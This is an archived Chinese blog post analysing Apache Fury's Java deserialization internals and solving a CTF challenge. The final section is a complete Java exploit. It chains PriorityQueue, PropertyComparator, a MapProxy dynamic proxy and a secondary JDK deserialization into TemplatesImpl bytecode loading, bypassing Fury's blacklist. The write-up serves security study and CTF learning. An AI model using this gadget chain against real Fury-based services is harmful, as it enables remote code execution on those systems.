---
title: Fury反序列化
author: AsaL1n
blog_name: A day in AsaL1n
blog_url: https://asal1n.github.io/
source_url: https://asal1n.github.io/2025/03/02/JAVA%20Fury%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96
published_at: '2025-03-01'
archived_at: '2026-12-29'
category: 01-web-security
tags: []
summary: Fury反序列化 网上没找到相关的文章，自己瞎几把分析玩的 官方文档如下 https://fury.apache.org/zh-CN/docs/guide/java_object_graph_guide 依赖 1234567<dependencies>
  <dependency> <groupId>org.apache....
license: 版权归原作者所有
content_hash: sha256:28adb556fa4e5766960812e358e6ebbfa09433a9222a6038173211cfcc546595
---

> **原文标题**：Fury反序列化
> **作者 / 博客**：AsaL1n（[A day in AsaL1n](https://asal1n.github.io/)）
> **原文链接**：<https://asal1n.github.io/2025/03/02/JAVA%20Fury%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96>
> **发布日期**：2025-03-01 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> ~~网上没找到相关的文章，自己瞎几把分析玩的~~
>
> 官方文档如下
>
> <https://fury.apache.org/zh-CN/docs/guide/java_object_graph_guide>

依赖

```xml
<dependencies>
        <dependency>
            <groupId>org.apache.fury</groupId>
            <artifactId>fury-core</artifactId>
            <version>0.10.0</version>
        </dependency>
    </dependencies>
```

## 序列化

fury提供了一种不同于jdk原生序列化的方式，被序列化的类不需要实现序列化的接口，直接就可以序列化

例子：序列化的类

```java
import java.io.FileInputStream;
import java.io.IOException;
import java.io.ObjectInputStream;
import java.io.Serializable;

public class User implements Serializable {
    private String username;
    private String password;
    private boolean isAdmin;

    // 构造方法
    public User(String username, String password, boolean isAdmin) {
        this.username = username;
        this.password = password;
        this.isAdmin = isAdmin;
    }

    public User() {}

    public String getUsername() {
        return username;
    }

    public void setUsername(String username) {
        this.username = username;
    }

    public String getPassword() {
        return password;
    }

    public void setPassword(String password) {
        this.password = password;
    }

    public boolean isAdmin() {
        return isAdmin;
    }

    public void setAdmin(boolean admin) {
        isAdmin = admin;
    }

    @Override
    public String toString() {
        return "User{" +
                "username='" + username + '\'' +
                ", password='" + password + '\'' +
                ", isAdmin=" + isAdmin +
                '}';
    }

}
```

序列化代码如下

```java
Fury fury = Fury.builder().withLanguage(Language.JAVA).build();
User user = new User("AsaL1n","password",true);
fury.register(User.class);
byte[] bytes = fury.serialize(user);
Object test =fury.deserialize(bytes);
```

​ fury序列化对象的时候需要选择，序列化的类需要使用register注册，或者设置requireClassRegistration为false，否则序列化的时候会抛出错误

![image-20250225113601527](./images/01.webp)

![image-20250225114227772](./images/02.webp)

​ 需要注意的是，这里注册类序列化类之后序列化的字节流和开启requireClassRegistration之后序列化的字节流是不同的，后面反序列化的时候走的过程也有区别

```
Av/EAgEAIHBhc3N3b3JkABhBc2FMMW4= //register
Av8BAAYDUkSIAQAgcGFzc3dvcmQAGEFzYUwxbg== //关闭c
```

> ~~说不定有什么用？~~

## 反序列化

![image-20250225114331741](./images/03.webp)

fury有一套自己的反序列化流程，调试一下看看

在classResolver的readClassInfo函数这里，存在对传入字节流的判断

![image-20250225203336641](./images/04.webp)

如果序列化的时候选择关闭requireClassRegistration，那么序列化的时候走入的就是上面这流程

继续跟进，会走入到getClassInfo函数这里，这里对传入的类进行了一个判断，如果这个类没有实现序列化接口，那么就会调用addSerializer为他添加序列化接口

![image-20250227084245810](./images/05.webp)

createSerializer方法里面调用了DisallowedList.checkNotInDisallowedList 判断是否在黑名单之内，如果在黑名单之内则报错

![image-20250225200940110](./images/06.webp)

还会调用isSecure 对这个传入的类进行判断，如果安全就会为它添加序列化接口

然后就调用readDataInternal方法，对传入的字节流进行递归还原。

这里具体实现方式是隐藏了，我没法调试进去。

但是可以看到调用了无参构造方法

![image-20250227084748748](./images/07.webp)

​ 然后就是直接对类成员值的设置，这里没有触发任何get/set方法。

​ 如果是没有设置requireClassRegistration为false，那么序列化的时候是走的是下面这个函数

![image-20250227085509345](./images/08.webp)

​ 在这里有一个判断，尝试从registeredId2ClassInfo这个参数里面取出对应classId的类。但是如果这个类没有注册，就会报错抛出。

后面的反序列化方式同上

在递归处理字节流的时候有这一步

![image-20250227185534276](./images/09.webp)

这里会调用之前添加的序列化器的getSerializer器的read方法

## Jutools

​ 这题其实是在黑名单外找一个tostring可以利用的类

> 官方wp [文章 - 第三届阿里云CTF官方Writeup - 先知社区](https://xz.aliyun.com/news/17029)

​ wp这里给出了一个反序列化链子

```
通过审计发现com.feilong.core.util.comparator.PropertyComparator的compare方法可以触发getter调用，然后利用动态代理触发MapProxy的invoke，到达BeanConverter的jdk二次反序列化点绕过黑名单
```

​ 主要是在PriorityQueue这个类里面添加的构造器CollectionSerializer，在他的read方法里面调用了readElements方法，触发了在他的父类李的方法，调用了readSameTypeElements，其中有一个add操作，这里的collection是PriorityQueue

​

![image-20250227191213482](./images/10.webp)

继续走下去，会触发这里的compare方法

![image-20250227191251703](./images/11.webp)

PropertyComparator的compare方法里面触发任意getter方法

![image-20250227191553482](./images/12.webp)

会触发getdigster这个方法，由于使用了代理，就会触发MapProxy的invoke，触发到达BeanConverter的jdk二次反序列化

![image-20250227191827038](./images/13.webp)

完整调用链如下

![image-20250227191846837](./images/14.webp)

exp

```java
import cn.hutool.core.map.MapProxy;
import cn.hutool.core.util.ReflectUtil;
import cn.hutool.core.util.SerializeUtil;
import com.feilong.core.util.comparator.PropertyComparator;
import com.feilong.lib.digester3.ObjectCreationFactory;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import org.apache.fury.Fury;
import org.apache.fury.config.Language;

import java.io.InputStream;
import java.lang.reflect.Field;
import java.lang.reflect.Proxy;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.Base64;
import java.util.HashMap;
import java.util.Map;
import java.util.PriorityQueue;

public class Main {

    static void setFieldValue(Object obj, String fieldName, Object value) throws Exception {
        Field declaredField = obj.getClass().getDeclaredField(fieldName);
        declaredField.setAccessible(true);
        declaredField.set(obj, value);
    }

    public static void main(String[] args) throws Exception {
        ///templates

        byte[] code = Files.readAllBytes(Paths.get("D:\\Desktop\\life\\ctf\\src\\main\\java\\org\\example\\bad.class"));
        TemplatesImpl tmpl      = new TemplatesImpl();
        Field    bytecodes = TemplatesImpl.class.getDeclaredField("_bytecodes");
        bytecodes.setAccessible(true);
        bytecodes.set(tmpl, new byte[][]{code});
        Field name = TemplatesImpl.class.getDeclaredField("_name");
        name.setAccessible(true);
        name.set(tmpl, "hello");

        TemplatesImpl tmpl1      = new TemplatesImpl();
        Field    bytecodes1 = TemplatesImpl.class.getDeclaredField("_bytecodes");
        bytecodes1.setAccessible(true);
        bytecodes1.set(tmpl1, new byte[][]{code});
        Field name1 = TemplatesImpl.class.getDeclaredField("_name");
        name1.setAccessible(true);
        name1.set(tmpl1, "hello2");
        ///templates
        String prop = "digester";
        PropertyComparator propertyComparator = new PropertyComparator(prop);
        Fury fury = Fury.builder().withLanguage(Language.JAVA)
                .requireClassRegistration(false)
                .build();
        ////jdk

        Object templatesImpl1 = tmpl1;
        Object templatesImpl = tmpl;

        PropertyComparator propertyComparator1 = new PropertyComparator("outputProperties");

        PriorityQueue priorityQueue1 = new PriorityQueue(2, propertyComparator1);
        ReflectUtil.setFieldValue(priorityQueue1, "size", "2");
        Object[] objectsjdk = {templatesImpl1, templatesImpl};
        setFieldValue(priorityQueue1, "queue", objectsjdk);
        /////jdk

        byte[] data = SerializeUtil.serialize(priorityQueue1);

        Map hashmap = new HashMap();
        hashmap.put(prop, data);

        MapProxy mapProxy = new MapProxy(hashmap);
        ObjectCreationFactory  test = (ObjectCreationFactory) Proxy.newProxyInstance(ObjectCreationFactory.class.getClassLoader(), new Class[]{ObjectCreationFactory.class}, mapProxy);
        ObjectCreationFactory  test1 = (ObjectCreationFactory) Proxy.newProxyInstance(ObjectCreationFactory.class.getClassLoader(), new Class[]{ObjectCreationFactory.class}, mapProxy);

        PriorityQueue priorityQueue = new PriorityQueue(2, propertyComparator);
        ReflectUtil.setFieldValue(priorityQueue, "size", "2");
        Object[] objects = {test, test1};
        setFieldValue(priorityQueue, "queue", objects);

        byte[] serialize = fury.serialize(priorityQueue);
        fury.deserialize(serialize);
        System.out.println(Base64.getEncoder().encodeToString(serialize));

    }
}
```
